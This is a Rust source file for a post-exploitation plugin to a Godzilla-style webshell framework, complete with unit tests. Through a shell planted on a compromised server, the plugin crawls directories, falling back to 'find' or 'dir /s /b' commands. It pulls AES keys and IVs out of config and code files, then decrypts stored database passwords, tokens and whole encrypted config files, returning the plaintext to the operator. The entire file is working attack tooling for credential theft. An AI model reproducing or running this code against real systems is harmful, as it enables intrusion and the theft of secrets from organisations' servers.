//! OA / application config scanner + AES decryptor, running through the target shell.
//!
//! Godzilla-style plugin: it does not read files on the operator machine. It calls
//! `Operation::FileList` / `Operation::FileRead` through [`PluginCtx`] to walk a
//! directory on the target, discovers AES key/IV material embedded in config or code
//! files (properties / JSON / XML / YAML / PHP / Java ...), then decrypts:
//!   - AES-encrypted field values (e.g. `db.password=<base64>`, `"encryptedPwd": "..."`), and
//!   - whole encrypted config files (file content is pure base64/hex ciphertext).
//!
//! All AES modes supported by the host are tried (`CBC` with discovered/provided/zero IV
//! and `ECB`, 128/192/256-bit keys). Plaintext is returned in the JSON result.

use std::collections::{BTreeSet, VecDeque};
use std::sync::OnceLock;

use async_trait::async_trait;
use encoding_rs::GB18030;
use regex::Regex;
use serde_json::{json, Value};

use ws_core::blockcipher::{aes_cbc_decrypt, aes_ecb_decrypt};
use ws_core::encoding::b64_decode;
use ws_core::Result;
use ws_shell::{Operation, OperationResult};

use crate::registry::{schema_object, AccessMode, Plugin, PluginCtx, PluginMeta, PluginOutput};
use crate::task::TaskHandle;

use super::meta;

const DEFAULT_DEPTH: usize = 4;
const MAX_DEPTH: usize = 8;
const DEFAULT_MAX_FILES: usize = 120;
const MAX_FILES: usize = 300;
const MAX_FILE_BYTES: usize = 512 * 1024;
const MAX_TOTAL_READ: usize = 4 * 1024 * 1024;
const MAX_PLAINTEXT: usize = 32 * 1024;
const MAX_DECRYPT_TRIES: usize = 400;

const CANDIDATE_EXTS: &[&str] = &[
    "config",
    "json",
    "yml",
    "yaml",
    "xml",
    "properties",
    "ini",
    "conf",
    "cfg",
    "env",
    "php",
    "java",
    "js",
    "ts",
    "py",
    "go",
    "cs",
    "asp",
    "aspx",
    "jsp",
    "txt",
    "key",
    "secret",
    "pem",
    "toml",
    "dat",
    "db",
    "log",
];
const SKIP_DIRS: &[&str] = &[
    "node_modules",
    ".git",
    ".svn",
    "logs",
    "log",
    "temp",
    "tmp",
    "cache",
    "uploads",
    "upload",
    "static",
    "assets",
    "images",
    "img",
    "css",
    "fonts",
    "plugins",
    "lib",
    "bin",
    "obj",
    "backup",
    "bak",
];

#[derive(Clone, Debug)]
struct RemoteFile {
    path: String,
    text: String,
}

#[derive(Clone, Debug)]
struct KeyMaterial {
    file: String,
    name: String,
    raw: String,
    bytes: Vec<u8>,
    encoding: &'static str,
    is_iv: bool,
}

// ---------------------------------------------------------------------------
// Regexes
// ---------------------------------------------------------------------------

fn re_key_assign() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)([A-Za-z0-9_.\-]*(?:aes[._-]?key|encrypt(?:ion)?[._-]?key|secret[._-]?key|jasypt\.encryptor\.password|aeskey|encryptkey|secretkey|aes[._-]?iv|iv[._-]?param|ivparam|ivspec|init[._-]?vector|initvector)[A-Za-z0-9_.\-]*)\s*["']?\s*(?::|=>|=)\s*(?:"([^"\r\n]{4,256})"|'([^'\r\n]{4,256})'|([^\s,;#}\r\n]{4,256}))"#,
        )
        .expect("valid key regex")
    })
}

fn re_php_define() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)define\s*\(\s*["']([A-Z0-9_]*(?:AES|KEY|IV|ENCRYPT)[A-Z0-9_]*)["']\s*,\s*["']([^"']{4,256})["']\s*\)"#,
        )
        .expect("valid define regex")
    })
}

fn re_field_value() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)([A-Za-z0-9_.\-]*(?:password|passwd|pwd|secret|token|cipher|ciphertext|encrypted|encrypt|credential)[A-Za-z0-9_.\-]*)\s*["']?\s*(?::|=>|=)\s*["']?\s*([A-Za-z0-9+/=_.\-]{16,8192})"#,
        )
        .expect("valid field regex")
    })
}

fn re_quoted_token() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"["']([A-Za-z0-9+/=_-]{24,8192})["']"#).expect("valid token regex")
    })
}

fn re_hex_key() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"\b[0-9a-fA-F]{32}\b|\b[0-9a-fA-F]{48}\b|\b[0-9a-fA-F]{64}\b")
            .expect("valid hex regex")
    })
}

// ---------------------------------------------------------------------------
// Key / ciphertext material decoding
// ---------------------------------------------------------------------------

fn decode_b64_flexible(s: &str) -> Option<Vec<u8>> {
    let mut t = s.trim().replace('-', "+").replace('_', "/");
    while !t.len().is_multiple_of(4) {
        t.push('=');
    }
    b64_decode(&t).ok()
}

/// Decode a key/IV string in hex, base64 (wrapped in `base64(...)` / `ENC(...)` or
/// prefixed `hex:`/`base64:`) or raw ASCII.
fn parse_key_material(raw: &str) -> Option<(Vec<u8>, &'static str)> {
    let mut s = raw.trim().trim_matches(|c| c == '"' || c == '\'').trim();
    let lower = s.to_ascii_lowercase();
    for prefix in ["base64(", "base64url(", "enc(", "hex("] {
        if lower.starts_with(prefix) && s.ends_with(')') {
            s = s[prefix.len()..s.len() - 1]
                .trim()
                .trim_matches(|c| c == '"' || c == '\'');
            break;
        }
    }
    if let Some(rest) = s.strip_prefix("hex:").or_else(|| s.strip_prefix("HEX:")) {
        if let Ok(v) = hex::decode(rest.trim()) {
            if matches!(v.len(), 16 | 24 | 32) {
                return Some((v, "hex"));
            }
        }
    }
    if let Some(rest) = s
        .strip_prefix("base64:")
        .or_else(|| s.strip_prefix("BASE64:"))
    {
        if let Some(v) = decode_b64_flexible(rest) {
            if matches!(v.len(), 16 | 24 | 32) {
                return Some((v, "base64"));
            }
        }
    }
    if s.len() >= 32 && s.len() % 2 == 0 && s.bytes().all(|b| b.is_ascii_hexdigit()) {
        if let Ok(v) = hex::decode(s) {
            if matches!(v.len(), 16 | 24 | 32) {
                return Some((v, "hex"));
            }
        }
    }
    if let Some(v) = decode_b64_flexible(s) {
        if matches!(v.len(), 16 | 24 | 32) {
            return Some((v, "base64"));
        }
    }
    let bytes = s.as_bytes();
    if matches!(bytes.len(), 16 | 24 | 32) {
        return Some((bytes.to_vec(), "ascii"));
    }
    None
}

/// Decode a ciphertext value (hex or base64, padded or not) into AES block-aligned bytes.
fn decode_ciphertext(raw: &str) -> Option<Vec<u8>> {
    let t = raw
        .trim()
        .trim_matches(|c| c == '"' || c == '\'')
        .trim_end_matches([';', ',']);
    if t.len() < 22 {
        return None;
    }
    if t.len() % 2 == 0 && t.bytes().all(|b| b.is_ascii_hexdigit()) {
        if let Ok(v) = hex::decode(t) {
            if v.len() >= 16 && v.len() % 16 == 0 {
                return Some(v);
            }
        }
    }
    if let Some(v) = decode_b64_flexible(t) {
        if v.len() >= 16 && v.len() % 16 == 0 {
            let all_printable = v
                .iter()
                .all(|b| *b == b'\n' || *b == b'\r' || *b == b'\t' || (0x20..0x7f).contains(b));
            if !all_printable || t.len() >= 32 {
                return Some(v);
            }
        }
    }
    None
}

// ---------------------------------------------------------------------------
// AES decrypt attempts
// ---------------------------------------------------------------------------

fn plausible_text(bytes: &[u8]) -> Option<String> {
    if bytes.is_empty() {
        return None;
    }
    let s = match std::str::from_utf8(bytes) {
        Ok(s) => s.to_string(),
        Err(_) => {
            let (cow, _, had_errors) = GB18030.decode(bytes);
            if had_errors {
                return None;
            }
            cow.into_owned()
        }
    };
    if s.contains('\u{FFFD}') {
        return None;
    }
    let total = s.chars().count();
    if total == 0 {
        return None;
    }
    let bad = s
        .chars()
        .filter(|c| c.is_control() && !matches!(c, '\n' | '\r' | '\t'))
        .count();
    if bad * 20 > total {
        return None;
    }
    Some(s)
}

fn try_decrypt_one(
    cipher: &[u8],
    keys: &[KeyMaterial],
    ivs: &[Vec<u8>],
    mode: &str,
    budget: &mut usize,
) -> Option<(String, String, KeyMaterial)> {
    if keys.is_empty() || *budget == 0 {
        return None;
    }
    let mut zero_iv = vec![0u8; 16];
    let mut iv_candidates: Vec<Vec<u8>> = ivs.to_vec();
    if !iv_candidates
        .iter()
        .any(|v| v.as_slice() == zero_iv.as_slice())
    {
        iv_candidates.push(std::mem::take(&mut zero_iv));
    }
    for key in keys {
        if *budget == 0 {
            break;
        }
        let bits = key.bytes.len() * 8;
        if mode != "ecb" {
            for iv in &iv_candidates {
                if *budget == 0 {
                    break;
                }
                *budget -= 1;
                if let Ok(pt) = aes_cbc_decrypt(&key.bytes, iv, cipher) {
                    if let Some(text) = plausible_text(&pt) {
                        return Some((format!("aes-{bits}-cbc"), text, key.clone()));
                    }
                }
            }
        }
        if mode != "cbc" && *budget > 0 {
            *budget -= 1;
            if let Ok(pt) = aes_ecb_decrypt(&key.bytes, cipher) {
                if let Some(text) = plausible_text(&pt) {
                    return Some((format!("aes-{bits}-ecb"), text, key.clone()));
                }
            }
        }
    }
    None
}

// ---------------------------------------------------------------------------
// Discovery helpers
// ---------------------------------------------------------------------------

fn is_iv_name(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    n.contains("iv") || n.contains("vector")
}

fn discover_key_material(files: &[RemoteFile]) -> Vec<KeyMaterial> {
    let mut out: Vec<KeyMaterial> = Vec::new();
    let mut seen: BTreeSet<(Vec<u8>, bool)> = BTreeSet::new();
    let mut push = |m: KeyMaterial| {
        if !m.bytes.is_empty() && seen.insert((m.bytes.clone(), m.is_iv)) {
            out.push(m);
        }
    };

    for file in files {
        let lower = file.text.to_ascii_lowercase();
        let mentions_aes = lower.contains("aes") || lower.contains("encrypt");
        // 1) Named key/IV assignments across properties/JSON/XML/YAML/PHP/Java.
        for caps in re_key_assign().captures_iter(&file.text) {
            let name = caps.get(1).map(|m| m.as_str()).unwrap_or_default();
            let value = caps
                .get(2)
                .or_else(|| caps.get(3))
                .or_else(|| caps.get(4))
                .map(|m| m.as_str())
                .unwrap_or_default();
            let is_iv = is_iv_name(name);
            if let Some((bytes, encoding)) = parse_key_material(value) {
                push(KeyMaterial {
                    file: file.path.clone(),
                    name: name.to_string(),
                    raw: value.to_string(),
                    bytes,
                    encoding,
                    is_iv,
                });
            }
        }
        // 2) PHP define('AES_KEY', '...').
        for caps in re_php_define().captures_iter(&file.text) {
            let name = caps.get(1).map(|m| m.as_str()).unwrap_or_default();
            let value = caps.get(2).map(|m| m.as_str()).unwrap_or_default();
            let is_iv = is_iv_name(name);
            if let Some((bytes, encoding)) = parse_key_material(value) {
                push(KeyMaterial {
                    file: file.path.clone(),
                    name: name.to_string(),
                    raw: value.to_string(),
                    bytes,
                    encoding,
                    is_iv,
                });
            }
        }
        // 3) Generic hex keys when the file mentions AES/encryption.
        if mentions_aes {
            for m in re_hex_key().find_iter(&file.text) {
                if let Some((bytes, encoding)) = parse_key_material(m.as_str()) {
                    // Prefer IV only if the line around the match says "iv".
                    let is_iv = false;
                    push(KeyMaterial {
                        file: file.path.clone(),
                        name: "(generic-hex)".into(),
                        raw: m.as_str().to_string(),
                        bytes,
                        encoding,
                        is_iv,
                    });
                }
            }
        }
    }
    // Deduplicate identical AES keys (a key referenced in several files: keep first).
    out
}

fn collect_value_candidates(file: &RemoteFile) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = Vec::new();
    let mut seen = BTreeSet::new();
    for caps in re_field_value().captures_iter(&file.text) {
        let field = caps.get(1).map(|m| m.as_str()).unwrap_or("value");
        let value = caps.get(2).map(|m| m.as_str()).unwrap_or_default();
        if value.len() >= 22 && seen.insert(value.to_string()) {
            out.push((field.to_string(), value.to_string()));
        }
    }
    let lower = file.text.to_ascii_lowercase();
    if lower.contains("aes") || lower.contains("encrypt") {
        for caps in re_quoted_token().captures_iter(&file.text) {
            let value = caps.get(1).map(|m| m.as_str()).unwrap_or_default();
            if value.len() >= 24 && seen.insert(value.to_string()) {
                out.push(("(quoted)".to_string(), value.to_string()));
            }
        }
    }
    out
}

// ---------------------------------------------------------------------------
// Remote filesystem crawl
// ---------------------------------------------------------------------------

fn join_path(root: &str, name: &str, windows: bool) -> String {
    let sep = if windows || root.contains('\\') {
        '\\'
    } else {
        '/'
    };
    let root = root.trim_end_matches(['/', '\\']);
    if root.is_empty() || root == "." {
        format!(".{sep}{name}")
    } else {
        format!("{root}{sep}{name}")
    }
}

fn candidate_file(name: &str, size: u64) -> bool {
    if size as usize > MAX_FILE_BYTES {
        return false;
    }
    let lower = name.to_ascii_lowercase();
    if lower == "web.config"
        || lower == "app.config"
        || lower == ".env"
        || lower == "config"
        || lower == "database"
    {
        return true;
    }
    if lower.ends_with(".config") {
        return true;
    }
    match lower.rsplit_once('.') {
        Some((_, ext)) => CANDIDATE_EXTS.contains(&ext),
        None => false,
    }
}

fn decode_bytes(raw: &[u8]) -> String {
    match std::str::from_utf8(raw) {
        Ok(s) => s.trim_start_matches('\u{feff}').to_string(),
        Err(_) => {
            let (cow, _, had_errors) = GB18030.decode(raw);
            if had_errors {
                String::from_utf8_lossy(raw).into_owned()
            } else {
                cow.into_owned()
            }
        }
    }
}

async fn read_remote_text(
    ctx: &PluginCtx,
    path: &str,
    warnings: &mut Vec<String>,
) -> Option<String> {
    match ctx
        .exec(Operation::FileRead {
            path: path.to_string(),
        })
        .await
    {
        Ok(OperationResult::FileData { data_b64 }) => match b64_decode(&data_b64) {
            Ok(bytes) if bytes.len() <= MAX_FILE_BYTES => Some(decode_bytes(&bytes)),
            Ok(_) => {
                warnings.push(format!("skip large file: {path}"));
                None
            }
            Err(e) => {
                warnings.push(format!("decode {path}: {e}"));
                None
            }
        },
        Ok(other) => {
            warnings.push(format!("unexpected FileRead result for {path}: {other:?}"));
            None
        }
        Err(e) => {
            warnings.push(format!("read {path}: {e}"));
            None
        }
    }
}

struct CrawlResult {
    files: Vec<RemoteFile>,
    warnings: Vec<String>,
}

async fn crawl_remote(
    ctx: &PluginCtx,
    root: &str,
    depth: usize,
    max_files: usize,
    windows: bool,
) -> CrawlResult {
    let mut files: Vec<RemoteFile> = Vec::new();
    let mut warnings: Vec<String> = Vec::new();
    let mut total_bytes = 0usize;
    let mut queue: VecDeque<(String, usize)> = VecDeque::new();
    queue.push_back((root.to_string(), 0));

    while let Some((dir, cur_depth)) = queue.pop_front() {
        if files.len() >= max_files || total_bytes >= MAX_TOTAL_READ {
            break;
        }
        match ctx.exec(Operation::FileList { path: dir.clone() }).await {
            Ok(OperationResult::Files(entries)) => {
                for entry in entries {
                    if files.len() >= max_files || total_bytes >= MAX_TOTAL_READ {
                        break;
                    }
                    let full = if entry.path.trim().is_empty() {
                        join_path(&dir, &entry.name, windows)
                    } else {
                        entry.path.clone()
                    };
                    if entry.is_dir {
                        let lname = entry.name.to_ascii_lowercase();
                        if cur_depth < depth && !SKIP_DIRS.contains(&lname.as_str()) {
                            queue.push_back((full, cur_depth + 1));
                        }
                        continue;
                    }
                    if !candidate_file(&entry.name, entry.size) {
                        continue;
                    }
                    if let Some(text) = read_remote_text(ctx, &full, &mut warnings).await {
                        total_bytes += text.len();
                        files.push(RemoteFile { path: full, text });
                    }
                }
            }
            Ok(other) => {
                warnings.push(format!(
                    "FileList({dir}) unsupported/failed: {}",
                    match other {
                        OperationResult::Text { text } => text,
                        other => format!("{other:?}"),
                    }
                ));
            }
            Err(e) => {
                warnings.push(format!("FileList({dir}) failed: {e}"));
                // Fallback: command-based discovery on the root directory.
                if cur_depth == 0 {
                    let cmd = if windows {
                        format!("cmd /c dir /s /b \"{}\"", root)
                    } else {
                        format!("find \"{}\" -maxdepth {} -type f 2>/dev/null", root, depth)
                    };
                    if let Ok(OperationResult::Cmd { stdout, .. }) =
                        ctx.exec(Operation::Cmd { command: cmd }).await
                    {
                        for line in stdout.lines().map(str::trim).filter(|l| !l.is_empty()) {
                            if files.len() >= max_files {
                                break;
                            }
                            let name = line.rsplit(['/', '\\']).next().unwrap_or(line);
                            if !candidate_file(name, 0) {
                                continue;
                            }
                            if let Some(text) = read_remote_text(ctx, line, &mut warnings).await {
                                total_bytes += text.len();
                                files.push(RemoteFile {
                                    path: line.to_string(),
                                    text,
                                });
                            }
                        }
                    }
                }
            }
        }
    }
    CrawlResult { files, warnings }
}

// ---------------------------------------------------------------------------
// Plugin
// ---------------------------------------------------------------------------

pub struct OaConfigDecryptPlugin;

#[async_trait]
impl Plugin for OaConfigDecryptPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "oa.config.decrypt",
            "OA 配置读取与 AES 解密",
            "post",
            "通过目标 shell 扫描指定目录下的配置文件，自动发现 AES key/iv 并解密 AES 加密的字段值或整份配置文件",
            AccessMode::ReadOnly,
            schema_object(
                json!({
                    "dir": {
                        "type": "string",
                        "description": "目标上要扫描的目录（默认 .）"
                    },
                    "depth": {
                        "type": "integer",
                        "description": "目录递归深度（默认 4，最大 8）"
                    },
                    "max_files": {
                        "type": "integer",
                        "description": "最多读取的文件数（默认 120）"
                    },
                    "key": {
                        "type": "string",
                        "description": "可选：显式指定的 AES 密钥（hex/base64/ascii，16/24/32 字节）"
                    },
                    "iv": {
                        "type": "string",
                        "description": "可选：显式指定的 AES IV（hex/base64/ascii，16 字节）"
                    },
                    "mode": {
                        "type": "string",
                        "enum": ["auto", "cbc", "ecb"],
                        "description": "AES 模式，默认 auto（CBC 优先，再试 ECB）"
                    }
                }),
                &[],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let dir = params
            .get("dir")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or(".");
        let depth = params
            .get("depth")
            .and_then(Value::as_u64)
            .map(|v| v as usize)
            .unwrap_or(DEFAULT_DEPTH)
            .clamp(0, MAX_DEPTH);
        let max_files = params
            .get("max_files")
            .and_then(Value::as_u64)
            .map(|v| v as usize)
            .unwrap_or(DEFAULT_MAX_FILES)
            .clamp(1, MAX_FILES);
        let mode = params
            .get("mode")
            .and_then(Value::as_str)
            .map(|s| s.to_ascii_lowercase())
            .filter(|s| matches!(s.as_str(), "auto" | "cbc" | "ecb"))
            .unwrap_or_else(|| "auto".to_string());

        let windows = match ctx.exec(Operation::Info).await {
            Ok(OperationResult::Basic(info)) => info.os.to_ascii_lowercase().contains("win"),
            _ => cfg!(windows),
        };

        let crawl = crawl_remote(ctx, dir, depth, max_files, windows).await;
        let files = crawl.files;
        let mut warnings = crawl.warnings;

        // Discover key / IV material from files + explicit params.
        let mut key_materials = discover_key_material(&files);
        let mut ivs: Vec<Vec<u8>> = Vec::new();
        // Explicit key/IV params take priority.
        if let Some(raw) = params
            .get("key")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            if let Some((bytes, encoding)) = parse_key_material(raw) {
                key_materials.insert(
                    0,
                    KeyMaterial {
                        file: "(param)".into(),
                        name: "key".into(),
                        raw: raw.to_string(),
                        bytes,
                        encoding,
                        is_iv: false,
                    },
                );
            } else {
                warnings.push("explicit key could not be parsed".into());
            }
        }
        if let Some(raw) = params
            .get("iv")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            if let Some((bytes, encoding)) = parse_key_material(raw) {
                if bytes.len() == 16 {
                    ivs.insert(0, bytes.clone());
                    key_materials.push(KeyMaterial {
                        file: "(param)".into(),
                        name: "iv".into(),
                        raw: raw.to_string(),
                        bytes,
                        encoding,
                        is_iv: true,
                    });
                } else {
                    warnings.push("explicit iv must decode to 16 bytes".into());
                }
            } else {
                warnings.push("explicit iv could not be parsed".into());
            }
        }
        let mut key_and_ivs: Vec<KeyMaterial> = Vec::new();
        for m in key_materials {
            if m.is_iv {
                if m.bytes.len() == 16 && !ivs.contains(&m.bytes) {
                    ivs.push(m.bytes.clone());
                }
            } else if matches!(m.bytes.len(), 16 | 24 | 32)
                && !key_and_ivs.iter().any(|k| k.bytes == m.bytes)
            {
                key_and_ivs.push(m);
            }
        }

        let mut budget = MAX_DECRYPT_TRIES;
        let mut decrypted_values: Vec<Value> = Vec::new();
        let mut decrypted_files: Vec<Value> = Vec::new();
        if !key_and_ivs.is_empty() {
            for file in &files {
                if budget == 0 {
                    break;
                }
                // Field-level encrypted values.
                for (field, value) in collect_value_candidates(file) {
                    if budget == 0 {
                        break;
                    }
                    let Some(cipher) = decode_ciphertext(&value) else {
                        continue;
                    };
                    if let Some((algo, plaintext, key)) =
                        try_decrypt_one(&cipher, &key_and_ivs, &ivs, &mode, &mut budget)
                    {
                        let preview: String = value.chars().take(96).collect();
                        let truncated = plaintext.chars().count() > MAX_PLAINTEXT;
                        let shown: String = plaintext.chars().take(MAX_PLAINTEXT).collect();
                        decrypted_values.push(json!({
                            "file": file.path,
                            "field": field,
                            "ciphertext_preview": preview,
                            "key_file": key.file,
                            "key_name": key.name,
                            "key_encoding": key.encoding,
                            "key_bits": key.bytes.len() * 8,
                            "mode": algo,
                            "plaintext": shown,
                            "truncated": truncated,
                        }));
                    }
                }
                // Whole-file encryption: content is pure base64/hex ciphertext.
                if budget > 0 {
                    let trimmed = file.text.trim();
                    if trimmed.len() <= MAX_FILE_BYTES {
                        if let Some(cipher) = decode_ciphertext(trimmed) {
                            if cipher.len() >= 32 {
                                if let Some((algo, plaintext, key)) =
                                    try_decrypt_one(&cipher, &key_and_ivs, &ivs, &mode, &mut budget)
                                {
                                    let truncated = plaintext.chars().count() > MAX_PLAINTEXT;
                                    let shown: String =
                                        plaintext.chars().take(MAX_PLAINTEXT).collect();
                                    decrypted_files.push(json!({
                                        "file": file.path,
                                        "key_file": key.file,
                                        "key_name": key.name,
                                        "key_encoding": key.encoding,
                                        "key_bits": key.bytes.len() * 8,
                                        "mode": algo,
                                        "plaintext": shown,
                                        "truncated": truncated,
                                    }));
                                }
                            }
                        }
                    }
                }
            }
        } else {
            warnings.push(
                "no AES key found in scanned files (pass key/iv explicitly or widen dir/depth)"
                    .into(),
            );
        }

        if budget == 0 {
            warnings.push(format!(
                "decrypt attempts capped at {MAX_DECRYPT_TRIES}; narrow dir/depth for full coverage"
            ));
        }

        let success =
            !key_and_ivs.is_empty() || !decrypted_values.is_empty() || !decrypted_files.is_empty();
        let keys_json: Vec<Value> = key_and_ivs
            .iter()
            .map(|k| {
                json!({
                    "file": k.file,
                    "name": k.name,
                    "raw": k.raw,
                    "encoding": k.encoding,
                    "bits": k.bytes.len() * 8,
                    "hex": hex::encode(&k.bytes),
                })
            })
            .collect();
        let ivs_json: Vec<Value> = ivs
            .iter()
            .map(|iv| json!({ "hex": hex::encode(iv) }))
            .collect();
        let files_json: Vec<Value> = files
            .iter()
            .map(|f| json!({ "path": f.path, "size": f.text.len() }))
            .collect();

        Ok(PluginOutput::Json(json!({
            "success": success,
            "dir": dir,
            "target_os": if windows { "windows" } else { "unix" },
            "files_scanned": files.len(),
            "files": files_json,
            "keys_found": keys_json,
            "ivs_found": ivs_json,
            "decrypted_values": decrypted_values,
            "decrypted_files": decrypted_files,
            "warnings": warnings,
        })))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parse_key_material_hex_base64_ascii() {
        let hex_key = "00112233445566778899aabbccddeeff";
        let (b, enc) = parse_key_material(hex_key).unwrap();
        assert_eq!(enc, "hex");
        assert_eq!(b.len(), 16);
        let (b, enc) = parse_key_material("base64:MDEyMzQ1Njc4OWFiY2RlZg==").unwrap();
        assert_eq!(enc, "base64");
        assert_eq!(b, b"0123456789abcdef");
        let (b, enc) = parse_key_material("0123456789abcdef").unwrap();
        assert_eq!(enc, "ascii");
        assert_eq!(b, b"0123456789abcdef");
        assert!(parse_key_material("too-short").is_none());
    }

    #[test]
    fn discover_keys_from_config_formats() {
        let files = vec![
            RemoteFile {
                path: "/opt/app/aes.properties".into(),
                text: "aes.key = 00112233445566778899aabbccddeeff\naes.iv=ffeeddccbbaa99887766554433221100\n".into(),
            },
            RemoteFile {
                path: "/opt/app/config.json".into(),
                text: r#"{"aesKey":"MDEyMzQ1Njc4OWFiY2RlZg=="}"#.into(),
            },
            RemoteFile {
                path: "/opt/app/init.php".into(),
                text: "<?php define('AES_KEY', '0123456789abcdef');".into(),
            },
        ];
        let mats = discover_key_material(&files);
        let keys: Vec<&KeyMaterial> = mats.iter().filter(|m| !m.is_iv).collect();
        let ivs: Vec<&KeyMaterial> = mats.iter().filter(|m| m.is_iv).collect();
        assert!(keys
            .iter()
            .any(|k| k.bytes == hex::decode("00112233445566778899aabbccddeeff").unwrap()));
        assert!(keys.iter().any(|k| k.bytes == b"0123456789abcdef"));
        assert!(ivs
            .iter()
            .any(|m| m.bytes == hex::decode("ffeeddccbbaa99887766554433221100").unwrap()));
    }

    #[test]
    fn decrypt_cbc_ecb_value_and_whole_file() {
        let key = b"0123456789abcdef".to_vec();
        let iv = b"fedcba9876543210".to_vec();
        let ct_cbc = ws_core::blockcipher::aes_cbc_encrypt(&key, &iv, b"dbpass=CBC").unwrap();
        let ct_ecb =
            ws_core::blockcipher::aes_ecb_encrypt(&key, b"dbpass=ECB-0123456789abcdef").unwrap();
        let b64_cbc = ws_core::encoding::b64_encode(&ct_cbc);
        let hex_ecb = hex::encode(&ct_ecb);

        let file = RemoteFile {
            path: "/opt/app/db.properties".into(),
            text: format!("jdbc.password={b64_cbc}\nencryptedSecret={hex_ecb}\n"),
        };
        let mats = vec![KeyMaterial {
            file: "/opt/app/aes.properties".into(),
            name: "aes.key".into(),
            raw: "0123456789abcdef".into(),
            bytes: key.clone(),
            encoding: "ascii",
            is_iv: false,
        }];
        let ivs = vec![iv.clone()];
        let mut budget = 100;
        let mut found_cbc = false;
        let mut found_ecb = false;
        for (_field, value) in collect_value_candidates(&file) {
            if let Some(cipher) = decode_ciphertext(&value) {
                if let Some((algo, pt, _)) =
                    try_decrypt_one(&cipher, &mats, &ivs, "auto", &mut budget)
                {
                    if pt == "dbpass=CBC" {
                        assert!(algo.ends_with("-cbc"));
                        found_cbc = true;
                    } else if pt == "dbpass=ECB-0123456789abcdef" {
                        assert!(algo.ends_with("-ecb"));
                        found_ecb = true;
                    }
                }
            }
        }
        assert!(found_cbc && found_ecb, "cbc={found_cbc} ecb={found_ecb}");

        // Whole-file ciphertext.
        let whole = ws_core::encoding::b64_encode(&ct_cbc);
        let cipher = decode_ciphertext(&whole).unwrap();
        let (_, pt, _) = try_decrypt_one(&cipher, &mats, &ivs, "auto", &mut budget).unwrap();
        assert_eq!(pt, "dbpass=CBC");
    }

    #[test]
    fn candidate_files_filter() {
        assert!(candidate_file("Web.config", 10));
        assert!(candidate_file("aes.properties", 10));
        assert!(candidate_file("config.json", 10));
        assert!(!candidate_file("app.jar", 10));
        assert!(!candidate_file("big.json", (MAX_FILE_BYTES + 1) as u64));
    }
}
